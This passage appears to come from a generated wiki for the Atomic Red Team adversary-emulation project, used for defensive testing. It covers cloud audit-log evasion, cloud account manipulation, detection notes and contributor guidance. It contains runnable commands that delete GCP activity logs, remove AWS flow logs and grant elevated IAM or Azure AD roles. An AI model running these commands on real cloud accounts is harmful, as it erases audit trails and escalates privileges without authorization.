Sources: [atomics/T1562.008/T1562.008.yaml:123-163](), [atomics/T1562.008/T1562.008.yaml:400-444]()

### GCP Defense Evasion

The GCP defense evasion test attempts to delete Activity Event logs:

```sh
gcloud config set project #{project-id}
gcloud logging logs delete projects/#{project-id}/logs/cloudaudit.googleapis.com%2Factivity --quiet
```

This test demonstrates an attack pattern where adversaries try to delete audit logs to conceal their activities. However, it's important to note that GCP's Admin Activity, System Events, and Policy Deny logs cannot actually be deleted, so this command generates an error event with severity "ERROR".

Prerequisites:
- Google Cloud SDK (gcloud) installed
- Valid GCP credentials with appropriate permissions

Sources: [atomics/T1562.008/T1562.008.yaml:446-480]()

## Common Patterns and Test Implementation

### Test Structure and Dependencies

Most cloud defense evasion tests follow a common pattern:

| Component | Description |
|-----------|-------------|
| Prerequisites | Cloud SDK/CLI tools, credentials, infrastructure setup |
| Execution | Commands that perform the actual evasion technique |
| Cleanup | Restore original configuration and remove test artifacts |

Common prerequisites across cloud platforms:

1. **Authentication Tools**:
   - AWS: AWS CLI, credentials in `~/.aws/credentials`
   - Azure: Azure PowerShell modules (Az.Resources, AzureAD)
   - GCP: Google Cloud SDK (gcloud)
   - Office 365: ExchangeOnlineManagement PowerShell module

2. **Infrastructure Setup**:
   - Many tests use Terraform to create required cloud resources
   - Resources are typically cleaned up after test execution

Sources: [atomics/T1562.008/T1562.008.yaml:23-43](), [atomics/T1562.008/T1562.008.yaml:84-111](), [atomics/T1562.008/T1562.008.yaml:141-150](), [atomics/T1562.008/T1562.008.yaml:422-430](), [atomics/T1562.008/T1562.008.yaml:466-479]()

### Test Execution Flow

```mermaid
sequenceDiagram
    participant User as "Test Executor"
    participant Prereq as "Prerequisite Check"
    participant Cloud as "Cloud Provider"
    participant Cleanup as "Cleanup Process"
    
    User->>Prereq: Execute atomic test
    Prereq->>Prereq: Check required tools
    Prereq->>Prereq: Verify credentials
    Prereq->>Cloud: Create test resources (if needed)
    
    Cloud-->>Prereq: Resources created
    Prereq->>User: Prerequisites satisfied
    
    User->>Cloud: Execute evasion technique
    Cloud-->>User: Technique executed
    
    User->>Cleanup: Initiate cleanup
    Cleanup->>Cloud: Remove created resources
    Cloud-->>Cleanup: Resources removed
    Cleanup->>User: Test environment cleaned
```

Sources: [atomics/T1562.008/T1562.008.yaml:1-480]()

## Implementation Tools and Approaches

### Terraform for Infrastructure Setup

Many tests use Terraform to create and manage the test environment. Terraform files are stored in the repository and referenced in test dependencies:

```
cd "$PathToAtomicsFolder/T1562.008/src/T1562.008-1/"
terraform init
terraform apply -auto-approve
```

Cleanup typically includes destroying Terraform-managed resources:

```
cd "$PathToAtomicsFolder/T1562.008/src/T1562.008-1/"
terraform destroy -auto-approve
```

Sources: [atomics/T1562.008/T1562.008.yaml:41-43](), [atomics/T1562.008/T1562.008.yaml:49-51](), [atomics/T1562.008/T1562.008.yaml:109-111]()

### Stratus Red Team 

Several AWS tests leverage the Stratus Red Team tool developed by DataDog. This tool simplifies testing offensive techniques against live cloud environments:

```sh
./stratus warmup aws.defense-evasion.vpc-remove-flow-logs
./stratus detonate aws.defense-evasion.vpc-remove-flow-logs --force
```

The tool is automatically downloaded during prerequisite setup if not available:

```sh
if [ "$(uname)" == "Darwin" ]
then DOWNLOAD_URL=$(curl -s https://api.github.com/repos/DataDog/stratus-red-team/releases/latest | grep browser_download_url | grep Darwin_x86_64 | cut -d '"' -f 4); wget -q -O #{stratus_path}/stratus-red-team-latest.tar.gz $DOWNLOAD_URL
  tar -xzvf #{stratus_path}/stratus-red-team-latest.tar.gz --directory #{stratus_path}/
elif [ "$(expr substr $(uname) 1 5)" == "Linux" ]
then DOWNLOAD_URL=$(curl -s https://api.github.com/repos/DataDog/stratus-red-team/releases/latest | grep browser_download_url | grep linux_x86_64 | cut -d '"' -f 4) 
  wget -q -O #{stratus_path}/stratus-red-team-latest.tar.gz $DOWNLOAD_URL
  tar -xzvf #{stratus_path}/stratus-red-team-latest.tar.gz --directory #{stratus_path}/
fi
```

Sources: [atomics/T1562.008/T1562.008.yaml:164-216](), [atomics/T1562.008/T1562.008.yaml:219-272](), [atomics/T1562.008/T1562.008.yaml:274-327]()

## Detection Considerations

Understanding how cloud defense evasion techniques are implemented helps security teams develop effective detection strategies:

1. **Monitoring CloudTrail Management Events**: Watch for `UpdateTrail`, `StopLogging`, and `DeleteTrail` API calls
2. **S3 Bucket Policy Changes**: Monitor for lifecycle policy changes on buckets containing audit logs
3. **Azure Event Hub Changes**: Look for deletions of Event Hubs
4. **Office 365 Audit Configuration**: Monitor for changes to `Set-AdminAuditLogConfig` and `Set-MailboxAuditBypassAssociation`
5. **GCP Log Deletion Attempts**: Monitor for `google.logging.v2.LoggingServiceV2.DeleteLog` events

These tests are valuable for validating detection capabilities and ensuring that defense evasion attempts are properly detected and alerted.

Sources: [atomics/T1562.008/T1562.008.yaml:1-480]()

## Relationship to Other Techniques

Cloud defense evasion techniques are often used in conjunction with other cloud-specific attack techniques:

| Related Technique | Relationship |
|-------------------|-------------|
| [Cloud Account Manipulation](#6.2) | Defense evasion often follows account manipulation to hide malicious activities |
| [Cloud Infrastructure Discovery](#T1580) | Adversaries typically discover logging mechanisms before attempting to disable them |
| [Valid Accounts: Cloud Accounts](#T1078.004) | Compromised cloud accounts are used to execute defense evasion techniques |
| [Unsecured Credentials](#T1552) | Credentials obtained through credential access may enable defense evasion |

Sources: [atomics/T1098/T1098.yaml:104-129](), [atomics/T1580/T1580.yaml:1-94](), [atomics/T1078.004/T1078.004.yaml:1-179](), [atomics/T1552/T1552.yaml:1-71]()

## Summary

Cloud defense evasion techniques target logging and monitoring mechanisms across AWS, Azure, GCP, and Office 365 environments. The Atomic Red Team implementation provides practical tests to validate detection capabilities and improve security posture. These tests focus on:

1. Manipulating cloud audit logs (CloudTrail, Azure Event Hub, GCP Activity logs)
2. Disabling monitoring services (CloudWatch, Exchange audit logging)
3. Modifying log retention policies

Understanding these techniques is crucial for blue teams to develop robust detection and response capabilities for cloud environments.

---

# Page: Cloud Account Manipulation

# Cloud Account Manipulation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [atomics/T1078.004/T1078.004.yaml](atomics/T1078.004/T1078.004.yaml)
- [atomics/T1078.004/src/T1078.004-2/T1078.004-2.tf](atomics/T1078.004/src/T1078.004-2/T1078.004-2.tf)
- [atomics/T1078.004/src/T1078.004-2/terraform.tfvars](atomics/T1078.004/src/T1078.004-2/terraform.tfvars)
- [atomics/T1098/T1098.md](atomics/T1098/T1098.md)
- [atomics/T1098/T1098.yaml](atomics/T1098/T1098.yaml)
- [atomics/T1098/src/T1098-17/T1098-17.tf](atomics/T1098/src/T1098-17/T1098-17.tf)
- [atomics/T1098/src/T1098-17/terraform.tfvars](atomics/T1098/src/T1098-17/terraform.tfvars)
- [atomics/T1485/T1485.yaml](atomics/T1485/T1485.yaml)
- [atomics/T1485/src/T1485-4/T1485-4.tf](atomics/T1485/src/T1485-4/T1485-4.tf)
- [atomics/T1485/src/T1485-4/terraform.tfvars](atomics/T1485/src/T1485-4/terraform.tfvars)
- [atomics/T1552/T1552.md](atomics/T1552/T1552.md)
- [atomics/T1552/T1552.yaml](atomics/T1552/T1552.yaml)
- [atomics/T1562.008/T1562.008.yaml](atomics/T1562.008/T1562.008.yaml)
- [atomics/T1580/T1580.yaml](atomics/T1580/T1580.yaml)

</details>



## Purpose and Scope

This document provides an overview of cloud account manipulation techniques implemented in the Atomic Red Team framework. These techniques simulate adversarial tactics that manipulate cloud accounts to maintain access, elevate privileges, or extend control within cloud environments such as AWS, Azure, and GCP. This page focuses specifically on account manipulation activities within cloud environments, as distinguished from cloud defense evasion (covered in [Cloud Defense Evasion](#6.1)) and general account manipulation on other platforms.

Sources: [atomics/T1098/T1098.yaml:102-129](), [atomics/T1098/T1098.yaml:131-195]()

## Overview of Cloud Account Manipulation

Cloud account manipulation involves the modification of cloud user accounts, groups, roles, or permissions to achieve persistence or privilege escalation in cloud environments. Adversaries typically perform these actions after initially compromising cloud credentials, seeking to establish multiple pathways to maintain access and expand their reach within the cloud infrastructure.

### Key Cloud Account Manipulation Techniques

```mermaid
flowchart TD
    subgraph "Cloud Account Manipulation"
        direction LR
        A["Initial Access"] --> B["Account Manipulation"]
        B --> C1["Create Groups"]
        B --> C2["Add Users to Groups"]
        B --> C3["Add Users to Roles"]
        B --> C4["Add Service Principals to Roles"]
        B --> C5["Add Permissions to Applications"]
        B --> C6["Modify IAM Policies"]
        
        C1 --> D["Persistence"]
        C2 --> D
        C3 --> E["Privilege Escalation"]
        C4 --> E
        C5 --> E
        C6 --> D
        C6 --> E
    end
```

Sources: [atomics/T1098/T1098.yaml:102-129](), [atomics/T1098/T1098.yaml:131-195](), [atomics/T1098/T1098.yaml:263-338](), [atomics/T1098/T1098.yaml:340-416](), [atomics/T1098/T1098.yaml:418-531]()

## Cloud Platforms and Manipulation Techniques

The Atomic Red Team framework implements account manipulation tests across the three major cloud platforms: AWS, Azure, and GCP. Each platform has unique account models and manipulation techniques.

```mermaid
flowchart LR
    subgraph "Cloud Platforms"
        AWS["AWS"] --> AWS1["IAM Users"]
        AWS --> AWS2["IAM Groups"]
        AWS --> AWS3["IAM Roles"]
        AWS --> AWS4["IAM Policies"]
        
        Azure["Azure/Azure AD"] --> AZ1["Azure AD Users"]
        Azure --> AZ2["Azure AD Service Principals"]
        Azure --> AZ3["Azure AD Roles"]
        Azure --> AZ4["Azure RBAC Roles"]
        Azure --> AZ5["Application Permissions"]
        
        GCP["GCP"] --> GCP1["Service Accounts"]
        GCP --> GCP2["Service Account Keys"]
        GCP --> GCP3["IAM Custom Roles"]
    end
```

Sources: [atomics/T1098/T1098.yaml:102-129](), [atomics/T1078.004/T1078.004.yaml:5-56](), [atomics/T1078.004/T1078.004.yaml:125-178]()

### AWS Account Manipulation

In AWS, account manipulation primarily involves interactions with the Identity and Access Management (IAM) service. Common techniques include:

1. Creating new IAM groups and adding users to these groups
2. Modifying IAM policies to grant additional permissions
3. Creating or modifying IAM roles to enable cross-account access

#### AWS Group Creation and User Assignment

The Atomic Red Team includes a test that demonstrates creating an AWS group and adding a user to that group:

```mermaid
sequenceDiagram
    participant Attacker
    participant AWS_IAM
    
    Attacker->>AWS_IAM: aws iam create-group --group-name atomicredteam
    AWS_IAM-->>Attacker: Group created
    Attacker->>AWS_IAM: aws iam add-user-to-group --user-name atomicredteam --group-name atomicredteam
    AWS_IAM-->>Attacker: User added to group
```

Sources: [atomics/T1098/T1098.yaml:102-129]()

### Azure and Azure AD Account Manipulation

Azure and Azure AD (now Microsoft Entra ID) offer multiple account manipulation avenues:

1. Adding users or service principals to Azure AD roles
2. Adding users or service principals to Azure RBAC roles
3. Adding permissions to applications

#### Azure AD Role Assignment

The Atomic Red Team includes tests for adding both users and service principals to Azure AD roles:

```mermaid
sequenceDiagram
    participant Attacker
    participant AzureAD
    
    Attacker->>AzureAD: Connect-AzureAD
    Attacker->>AzureAD: Get-AzureADUser -Filter "DisplayName eq 'UserPrincipalName'"
    AzureAD-->>Attacker: User object
    Attacker->>AzureAD: Get-AzureADDirectoryRole -Filter "DisplayName eq 'RoleName'"
    AzureAD-->>Attacker: Role object
    Attacker->>AzureAD: Add-AzureADDirectoryRoleMember -ObjectId [roleId] -RefObjectId [userId]
    AzureAD-->>Attacker: Role assignment created
```

Sources: [atomics/T1098/T1098.yaml:131-195](), [atomics/T1098/T1098.yaml:196-261]()

#### Azure RBAC Role Assignment

The framework also includes tests for adding users and service principals to Azure RBAC roles at the subscription level:

```mermaid
sequenceDiagram
    participant Attacker
    participant Azure
    
    Attacker->>Azure: Connect-AzAccount
    Attacker->>Azure: Get user or service principal
    Azure-->>Attacker: Identity object
    Attacker->>Azure: Get-AzSubscription
    Azure-->>Attacker: Subscription object
    Attacker->>Azure: Get-AzRoleDefinition
    Azure-->>Attacker: Role definition
    Attacker->>Azure: New-AzRoleAssignment -ObjectId [objectId] -RoleDefinitionId [roleId] -Scope [subscriptionPath]
    Azure-->>Attacker: Role assignment created
```

Sources: [atomics/T1098/T1098.yaml:263-338](), [atomics/T1098/T1098.yaml:340-416]()

#### Application Permission Assignment

Azure applications can also be granted elevated permissions:

```mermaid
sequenceDiagram
    participant Attacker
    participant AzureAD
    
    Attacker->>AzureAD: Create or identify application
    Attacker->>AzureAD: Get Microsoft Graph Service Principal
    AzureAD-->>Attacker: Graph Service Principal
    Attacker->>AzureAD: Create RequiredResourceAccess object
    Attacker->>AzureAD: Add permission to ResourceAccess collection
    Attacker->>AzureAD: Set-AzureADApplication with new permissions
    Attacker->>AzureAD: New-AzureADServiceAppRoleAssignment
    AzureAD-->>Attacker: Permission granted
```

Sources: [atomics/T1098/T1098.yaml:418-531]()

### GCP Account Manipulation

In Google Cloud Platform, account manipulation focuses on service accounts and custom IAM roles:

1. Creating service accounts and service account keys
2. Creating custom IAM roles with specific permissions

#### GCP Service Account Creation

The Atomic Red Team includes a test for creating a GCP service account and associated key:

```mermaid
sequenceDiagram
    participant Attacker
    participant GCP_IAM
    
    Attacker->>GCP_IAM: gcloud config set project [project-id]
    Attacker->>GCP_IAM: gcloud iam service-accounts create [service-account-name]
    GCP_IAM-->>Attacker: Service account created
    Attacker->>GCP_IAM: gcloud iam service-accounts keys create [key-file] --iam-account=[email]
    GCP_IAM-->>Attacker: Service account key created
```

Sources: [atomics/T1078.004/T1078.004.yaml:5-56]()

#### GCP Custom IAM Role Creation

Creating custom IAM roles can grant specific permissions to identities:

```mermaid
sequenceDiagram
    participant Attacker
    participant GCP_IAM
    
    Attacker->>GCP_IAM: gcloud config set project [project-id]
    Attacker->>GCP_IAM: gcloud iam roles create [role-name] --description="[description]" --permissions=[permissions]
    GCP_IAM-->>Attacker: Custom role created
```

Sources: [atomics/T1078.004/T1078.004.yaml:125-178]()

## Implementation in Atomic Red Team

The Atomic Red Team framework implements cloud account manipulation techniques through atomic tests that demonstrate specific manipulation actions. These tests are defined in YAML files and can be executed to simulate adversarial activities.

### Atomic Test Structure

```mermaid
classDiagram
    class "Atomic Test" {
        +name: string
        +auto_generated_guid: string
        +description: string
        +supported_platforms: string[]
        +input_arguments: object
        +dependencies: object[]
        +executor: object
    }
    
    class "Input Arguments" {
        +name: string
        +description: string
        +type: string
        +default: string
    }
    
    class "Dependencies" {
        +description: string
        +prereq_command: string
        +get_prereq_command: string
    }
    
    class "Executor" {
        +name: string
        +command: string
        +cleanup_command: string
        +elevation_required: boolean
    }
    
    "Atomic Test" --> "Input Arguments" : contains
    "Atomic Test" --> "Dependencies" : contains
    "Atomic Test" --> "Executor" : contains
```

Sources: [atomics/T1098/T1098.yaml:102-129](), [atomics/T1098/T1098.yaml:131-195](), [atomics/T1078.004/T1078.004.yaml:5-56]()

### AWS Group Creation Example

The following table shows the key components of the AWS group creation and user assignment test:

| Component | Description |
|-----------|-------------|
| Name | AWS - Create a group and add a user to that group |
| GUID | 8822c3b0-d9f9-4daf-a043-49f110a31122 |
| Supported Platform | iaas:aws |
| Input Arguments | username: Name of the AWS group to create |
| Attack Command | `aws iam create-group --group-name #{username}` <br> `aws iam add-user-to-group --user-name #{username} --group-name #{username}` |
| Cleanup Command | `aws iam remove-user-from-group --user-name #{username} --group-name #{username}` <br> `aws iam delete-group --group-name #{username}` |

Sources: [atomics/T1098/T1098.yaml:102-129]()

### Azure AD Role Assignment Example

| Component | Description |
|-----------|-------------|
| Name | Azure AD - adding user to Azure AD role |
| GUID | 0e65ae27-5385-46b4-98ac-607a8ee82261 |
| Supported Platform | azure-ad |
| Input Arguments | username: Azure AD username <br> password: Azure AD password <br> user_principal_name: Target user <br> role_name: Target role |
| Attack Command | PowerShell commands to connect to Azure AD and add a user to a role |
| Cleanup Command | PowerShell commands to remove the user from the role |

Sources: [atomics/T1098/T1098.yaml:131-195]()

## Detection and Mitigation

### Detection Techniques

Cloud account manipulation can be detected through:

1. Monitoring cloud audit logs for account creation, role assignment, and permission changes
2. Establishing baselines for normal account management activities
3. Implementing alerting for suspicious account manipulation actions

### Key Audit Log Sources

| Cloud Platform | Audit Log Source |
|----------------|------------------|
| AWS | CloudTrail logs, particularly for IAM actions |
| Azure | Azure AD audit logs, Azure Activity logs |
| GCP | Cloud Audit Logs, particularly Admin Activity logs |

Sources: [atomics/T1562.008/T1562.008.yaml:3-47](), [atomics/T1562.008/T1562.008.yaml:446-479]()

### Mitigations

To mitigate the risk of unauthorized cloud account manipulation:

1. Implement least privilege principles for all cloud accounts
2. Use multi-factor authentication for privileged accounts
3. Implement just-in-time access for administrative actions
4. Regularly audit and review account permissions
5. Use service control policies (AWS), conditional access policies (Azure), or organization policies (GCP) to restrict account manipulation capabilities

## Relationship to Other MITRE ATT&CK Techniques

Cloud account manipulation (T1098) is related to several other techniques in the MITRE ATT&CK framework:

```mermaid
graph TD
    T1098["T1098 - Account Manipulation"]
    T1078["T1078 - Valid Accounts"]
    T1136["T1136 - Create Account"]
    T1562["T1562 - Impair Defenses"]
    T1580["T1580 - Cloud Infrastructure Discovery"]
    T1552["T1552 - Unsecured Credentials"]
    
    T1136 -->|"Precedes"| T1098
    T1098 -->|"Enables"| T1078
    T1098 -->|"Often combined with"| T1562
    T1580 -->|"Informs"| T1098
    T1552 -->|"Enables"| T1098
```

Sources: [atomics/T1098/T1098.yaml:1-3](), [atomics/T1078.004/T1078.004.yaml:1-4](), [atomics/T1562.008/T1562.008.yaml:1-2](), [atomics/T1580/T1580.yaml:1-3](), [atomics/T1552/T1552.yaml:1-3]()

## Conclusion

Cloud account manipulation represents a critical technique used by adversaries to maintain access and elevate privileges in cloud environments. The Atomic Red Team framework provides a comprehensive set of tests to simulate these techniques across AWS, Azure, and GCP, enabling organizations to test their detection and response capabilities.

By understanding and testing these techniques, security teams can better prepare for and defend against cloud-based attacks that leverage account manipulation as part of their tactics, techniques, and procedures.

---

# Page: Development and Contributions

# Development and Contributions

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/assign-labels.yml](.github/workflows/assign-labels.yml)
- [.github/workflows/generate-docs.yml](.github/workflows/generate-docs.yml)
- [.github/workflows/validate-atomics.yml](.github/workflows/validate-atomics.yml)
- [Gemfile](Gemfile)
- [atomic-red-team.gemspec](atomic-red-team.gemspec)
- [atomic_red_team/guid.py](atomic_red_team/guid.py)
- [atomics/T1020/T1020.yaml](atomics/T1020/T1020.yaml)
- [atomics/T1033/T1033.yaml](atomics/T1033/T1033.yaml)
- [poetry.lock](poetry.lock)
- [pyproject.toml](pyproject.toml)

</details>



This document provides comprehensive guidelines for developing and contributing to the Atomic Red Team project. It covers the entire contribution process from environment setup to test creation, validation, and submission. For specific information about test execution and usage, see [Core Concepts](#1.1), and for details about test structure, see [Atomic Test Structure](#3).

## Table of Contents

- [Development Environment Setup](#development-environment-setup)
- [Contribution Workflow](#contribution-workflow)
- [Creating New Atomic Tests](#creating-new-atomic-tests)
- [Test Validation](#test-validation)
- [Documentation Generation](#documentation-generation)
- [GUID Management](#guid-management)
- [Contribution Best Practices](#contribution-best-practices)

## Development Environment Setup

To contribute to Atomic Red Team, you'll need to set up a local development environment with the following dependencies:

1. **Python 3.11+**: Required for validation and documentation tools
2. **Poetry**: Used for Python dependency management
3. **Ruby**: Required for documentation generation

### Setting Up Your Environment

1. Clone the repository:
   ```bash
   git clone https://github.com/redcanaryco/atomic-red-team.git
   cd atomic-red-team
   ```

2. Install Poetry:
   ```bash
   pip install poetry
   ```

3. Install Python dependencies:
   ```bash
   poetry install
   ```

4. Install Ruby dependencies:
   ```bash
   bundle install
   ```

Sources: [pyproject.toml](), [Gemfile](), [atomic-red-team.gemspec]()

## Contribution Workflow

The diagram below illustrates the standard workflow for contributing to Atomic Red Team:

```mermaid
flowchart TD
    A["Fork Repository"] --> B["Set Up Environment"]
    B --> C["Create/Modify Atomic Test"]
    C --> D["Local Validation"]
    D -->|"Issues Found"| C
    D -->|"No Issues"| E["Create Pull Request"]
    E --> F["Automated CI Validation"]
    F -->|"Issues Found"| C
    F -->|"Pass"| G["Maintainer Review"]
    G -->|"Feedback"| C
    G -->|"Approved"| H["Merged to Master"]
    H --> I["Automated Documentation Generation"]
```

The contribution process includes several automated steps that help maintain quality and standardization:

1. **Automated Validation**: GitHub Actions automatically validate your atomic tests against the schema.
2. **Label Assignment**: Based on the tests you modify, labels and reviewers are automatically assigned to your PR.
3. **Documentation Generation**: Once merged, documentation is automatically updated.

Sources: [.github/workflows/validate-atomics.yml](), [.github/workflows/assign-labels.yml](), [.github/workflows/generate-docs.yml]()

## Creating New Atomic Tests

Atomic tests are defined in YAML files organized by ATT&CK technique IDs. Each technique has a corresponding YAML file located in the `atomics/[TECHNIQUE_ID]/` directory.

### Atomic Test Structure

```mermaid
classDiagram
    class "Technique YAML File" {
        attack_technique: string
        display_name: string
        atomic_tests: array
    }
    
    class "Atomic Test" {
        name: string
        auto_generated_guid: string
        description: string
        supported_platforms: array
        input_arguments: object
        dependencies: array
        executor: object
    }
    
    class "Input Argument" {
        description: string
        type: string
        default: value
    }
    
    class "Executor" {
        name: string
        command: string
        cleanup_command: string
        elevation_required: boolean
    }
    
    "Technique YAML File" --> "Atomic Test" : contains
    "Atomic Test" --> "Input Argument" : has
    "Atomic Test" --> "Executor" : has
```

### Creating a New Test

To create a new atomic test:

1. **Identify the appropriate ATT&CK technique** for your test
2. **Locate or create the technique YAML file** in the `atomics/[TECHNIQUE_ID]/` directory
3. **Add your test** to the `atomic_tests` array in the YAML file

Example minimal test structure:

```yaml
- name: My New Atomic Test
  description: |
    Description of what the test does and its purpose
  supported_platforms:
    - windows  # Supported platforms: windows, macos, linux, etc.
  input_arguments:
    my_argument:
      description: Description of the argument
      type: string
      default: default_value
  executor:
    name: command_prompt  # Executor type: command_prompt, powershell, sh, etc.
    command: |
      # Command to execute the test
      echo Hello World
    cleanup_command: |
      # Optional cleanup command
      del created_file.txt
```

Notes:
- The `auto_generated_guid` will be automatically added during the PR process
- Each test must have a unique name within its technique
- Ensure commands are properly escaped and formatted for the chosen executor

Sources: [atomics/T1033/T1033.yaml](), [atomics/T1020/T1020.yaml]()

## Test Validation

Before submitting a pull request, validate your tests locally to ensure they meet the project's requirements.

### Local Validation

Run validation using Poetry:

```bash
cd atomic-red-team
poetry run python runner.py validate
```

This will check your atomic tests against the schema and flag any issues.

### Automated CI Validation

When you create a pull request, GitHub Actions will automatically:

1. Validate all atomic tests
2. Generate appropriate labels for your PR
3. Assign relevant maintainers for review

The validation checks for:
- Proper YAML formatting
- Required fields
- Correct data types
- Conformance to the test schema

Sources: [.github/workflows/validate-atomics.yml]()

## Documentation Generation

Documentation for atomic tests is automatically generated when changes are merged to the master branch.

### Documentation Workflow

```mermaid
flowchart LR
    A["YAML Test Files"] --> B["GUID Generation"]
    B --> C["Documentation Generator"]
    C --> D["Markdown Docs"]
    C --> E["CSV Indexes"]
    C --> F["ATT&CK Navigator Layers"]
    C --> G["ATT&CK Matrices"]
```

The documentation system generates:
- Markdown documentation for each technique
- CSV indexes for easy searching and filtering
- ATT&CK Navigator layers for visualization
- Technique matrices organized by tactic

Sources: [.github/workflows/generate-docs.yml]()

## GUID Management

Each atomic test requires a unique GUID for tracking and reference. GUIDs are automatically generated during the PR process.

### How GUIDs Are Generated

```mermaid
flowchart TD
    A["New Atomic Test Added"] --> B["PR Created"]
    B --> C["GitHub Action"]
    C --> D["GUID Generation Script"]
    D --> E["Check Against used_guids.txt"]
    E --> F["Assign New UUID4"]
    F --> G["Update YAML File"]
    G --> H["Update used_guids.txt"]
```

The GUID generation script:
1. Checks for atomic tests without GUIDs
2. Generates a UUID4 for each test
3. Verifies it doesn't already exist in the used_guids.txt file
4. Updates the YAML file with the new GUID
5. Adds the GUID to the used_guids.txt file

Sources: [atomic_red_team/guid.py]()

## Contribution Best Practices

Follow these best practices to ensure your contributions are effective and easily accepted:

### Test Development

1. **Focus on real-world techniques**: Create tests that simulate actual adversary behaviors
2. **Keep tests simple**: Each test should focus on a single aspect of a technique
3. **Provide cleanup commands**: Ensure tests can be safely reversed
4. **Minimize dependencies**: Make tests as self-contained as possible
5. **Document thoroughly**: Provide clear descriptions of what the test does and why

### Technical Guidelines

1. **Use parameterization**: Leverage input arguments to make tests flexible
2. **Platform compatibility**: Clearly specify supported platforms
3. **Avoid hardcoding**: Use variables for paths, domains, and other environment-specific values
4. **Ensure idempotency**: Tests should be repeatable without side effects
5. **Test locally**: Verify your test works before submitting

### PR Submission

1. **Small, focused PRs**: Keep changes focused on a specific set of techniques
2. **Descriptive PR titles**: Clearly state what your PR is adding or modifying
3. **Link to references**: If applicable, link to ATT&CK technique pages or relevant research
4. **Respond to feedback**: Be prepared to iterate based on maintainer feedback

By following these guidelines, you'll help ensure that Atomic Red Team continues to grow as a high-quality resource for the security community.

---

# Page: Creating New Atomic Tests

# Creating New Atomic Tests

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/assign-labels.yml](.github/workflows/assign-labels.yml)
- [.github/workflows/generate-docs.yml](.github/workflows/generate-docs.yml)
- [.github/workflows/validate-atomics.yml](.github/workflows/validate-atomics.yml)
- [.github/workflows/validate-terraform.yml](.github/workflows/validate-terraform.yml)
- [Gemfile](Gemfile)
- [atomic-red-team.gemspec](atomic-red-team.gemspec)
- [atomic_red_team/atomic_doc_template.md.erb](atomic_red_team/atomic_doc_template.md.erb)
- [atomic_red_team/guid.py](atomic_red_team/guid.py)
- [atomics/T1003/T1003.md](atomics/T1003/T1003.md)
- [atomics/T1020/T1020.yaml](atomics/T1020/T1020.yaml)
- [atomics/T1027/T1027.md](atomics/T1027/T1027.md)
- [atomics/T1027/T1027.yaml](atomics/T1027/T1027.yaml)
- [atomics/T1033/T1033.yaml](atomics/T1033/T1033.yaml)
- [atomics/T1083/T1083.md](atomics/T1083/T1083.md)
- [atomics/T1090.001/T1090.001.yaml](atomics/T1090.001/T1090.001.yaml)
- [atomics/T1547.006/T1547.006.yaml](atomics/T1547.006/T1547.006.yaml)
- [atomics/T1547.006/src/macos_kextload.c](atomics/T1547.006/src/macos_kextload.c)
- [atomics/T1552.006/T1552.006.yaml](atomics/T1552.006/T1552.006.yaml)
- [atomics/T1553.004/T1553.004.md](atomics/T1553.004/T1553.004.md)
- [atomics/T1553.004/T1553.004.yaml](atomics/T1553.004/T1553.004.yaml)
- [atomics/T1569.002/T1569.002.yaml](atomics/T1569.002/T1569.002.yaml)
- [poetry.lock](poetry.lock)
- [pyproject.toml](pyproject.toml)

</details>



This page provides a comprehensive guide for creating new atomic tests for the Atomic Red Team framework. It covers the structure, format, and requirements for contributing effective tests that simulate adversary techniques mapped to the MITRE ATT&CK framework.

For information about validating tests and generating documentation, see [Test Validation and Documentation](#7.2).

## What are Atomic Tests?

Atomic tests are small, highly portable detection tests designed to map directly to specific techniques in the MITRE ATT&CK framework. Each test focuses on demonstrating a single technique or sub-technique in a controlled, measurable way.

```mermaid
flowchart LR
    A["MITRE ATT&CK Technique"] --> B["Atomic Test Definition"]
    B --> C["Test Execution"]
    C --> D["Validation of Security Controls"]
    
    style A stroke-width:2px
    style B stroke-width:2px
    style C stroke-width:2px
    style D stroke-width:2px
```

Sources:
- atomics/T1003/T1003.md
- atomics/T1027/T1027.yaml

## Atomic Test Structure

Each atomic test is defined in a YAML file within the repository's structure. These YAML files are organized by ATT&CK technique ID.

```mermaid
flowchart TD
    root["atomics/"] --> techFolder["T{technique-id}/"]
    techFolder --> yamlFile["{technique-id}.yaml"]
    techFolder --> mdFile["{technique-id}.md"]
    techFolder --> srcFolder["src/"]
    techFolder --> binFolder["bin/"]
    
    yamlFile --> |"Auto-generates"| mdFile
    
    class yamlFile,mdFile,srcFolder,binFolder,techFolder,root text-align:left
```

### YAML File Structure

The YAML file contains the complete definition of one or more atomic tests for a specific technique:

```mermaid
classDiagram
    class AtomicTestFile {
        attack_technique: string
        display_name: string
        atomic_tests: Test[]
    }
    
    class Test {
        name: string
        auto_generated_guid: string
        description: string
        supported_platforms: string[]
        input_arguments: Map~string, Argument~
        dependency_executor_name: string
        dependencies: Dependency[]
        executor: Executor
    }
    
    class Argument {
        description: string
        type: string
        default: any
    }
    
    class Dependency {
        description: string
        prereq_command: string
        get_prereq_command: string
    }
    
    class Executor {
        command: string
        cleanup_command: string
        name: string
        elevation_required: boolean
    }
    
    AtomicTestFile "1" *-- "many" Test
    Test "1" *-- "many" Argument
    Test "1" *-- "many" Dependency
    Test "1" *-- "1" Executor
```

Sources:
- atomics/T1027/T1027.yaml
- atomics/T1033/T1033.yaml
- atomics/T1569.002/T1569.002.yaml

## Creating a New Atomic Test

### Step 1: Identify the ATT&CK Technique

Choose the ATT&CK technique you want to implement. If you're unsure, review the [MITRE ATT&CK Matrix](https://attack.mitre.org/matrices/enterprise/) for ideas.

### Step 2: Locate or Create the Technique Directory

Check if a directory already exists for the technique in the `atomics/` directory:

```
atomics/T1234/  # Where T1234 is the technique ID
```

If not, create a new directory named after the technique ID.

### Step 3: Create or Edit the YAML File

If the YAML file doesn't already exist, create a new file named `[technique-id].yaml` in the technique directory. Follow this structure:

```yaml
attack_technique: T1234  # Replace with actual technique ID
display_name: Technique Name  # The official ATT&CK technique name
atomic_tests:
- name: Your Test Name
  description: |
    Detailed description of what the test does,
    how it works, and what it demonstrates.
    
    Upon successful execution, [describe expected outcome].
  supported_platforms:
  - windows  # Or other platforms: macos, linux, etc.
  input_arguments:
    arg_name:
      description: Description of the argument
      type: string  # string, path, url, integer, etc.
      default: Default value
  dependencies:
  - description: Description of prerequisite
    prereq_command: |
      Command to check if prerequisite is met
    get_prereq_command: |
      Command to satisfy the prerequisite
  executor:
    command: |
      Commands to execute the test
    cleanup_command: |
      Commands to clean up after the test
